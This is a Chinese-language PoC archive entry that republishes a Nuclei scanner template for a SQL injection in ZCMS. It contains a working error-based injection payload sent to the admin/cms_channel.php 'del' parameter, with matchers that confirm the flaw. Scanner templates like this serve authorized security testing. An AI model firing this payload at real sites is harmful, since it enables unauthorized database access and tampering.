---
title: 'zcms-v3-sqli: ZCMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ZCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zcms-v3-sqli.yaml
biupoc_url: https://poc.biu.life/ti/5Z7Dv4euVwaCY0Wj1AHlQB5qHG9043AzUky-SKxKTemlORDOPUQJ_veiaD6ADAgHy2OgwBHkCj9AaA
references:
- https://app.opencve.io/cve/?product=zcms&vendor=zcms_project
- https://www.exploit-db.com/exploits/37272
- https://nvd.nist.gov/vuln/detail/CVE-2015-7346
- https://github.com/jorycn/thinkphp-zcms/issues/2
- https://nvd.nist.gov/vuln/detail/CVE-2020-19705
- http://opencve.cisoteria.com/cve/CVE-2024-52724
- https://github.com/seedis/zzcms/blob/master/SQL%20injection%20in%20zs_elite.php.md
---

# zcms-v3-sqli: ZCMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5Z7Dv4euVwaCY0Wj1AHlQB5qHG9043AzUky-SKxKTemlORDOPUQJ_veiaD6ADAgHy2OgwBHkCj9AaA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ZCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ZCMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: zcms-v3-sqli

info:
  name: ZCMS - SQL Injection
  author: princechaddha
  severity: critical
  description: ZCMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.anquanke.com/post/id/183241
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: zcms,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/admin/cms_channel.php?del=123456+AND+(SELECT+1+FROM(SELECT+COUNT(*)%2cCONCAT(0x7e%2cmd5({{num}})%2c0x7e%2cFLOOR(RAND(0)*2))x+FROM+INFORMATION_SCHEMA.CHARACTER_SETS+GROUP+BY+x)a)--%2b'"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '{{md5({{num}})}}'
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ad8504b48ff0dd357f337ee644d6a6dfcfb3af1dc3d30d37dc11c5dfbdebaf5a022100b55810bbd56d7c68dd783badd8db974af73c126fcdfbf882576fde86a79fe9e9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zcms-v3-sqli-zcms-sql-injection.yaml`](../../pocs/2025/2025_zcms-v3-sqli-zcms-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zcms-v3-sqli.yaml
- https://app.opencve.io/cve/?product=zcms&vendor=zcms_project
- https://www.exploit-db.com/exploits/37272
- https://nvd.nist.gov/vuln/detail/CVE-2015-7346
- https://github.com/jorycn/thinkphp-zcms/issues/2
- https://nvd.nist.gov/vuln/detail/CVE-2020-19705
- http://opencve.cisoteria.com/cve/CVE-2024-52724
- https://github.com/seedis/zzcms/blob/master/SQL%20injection%20in%20zs_elite.php.md
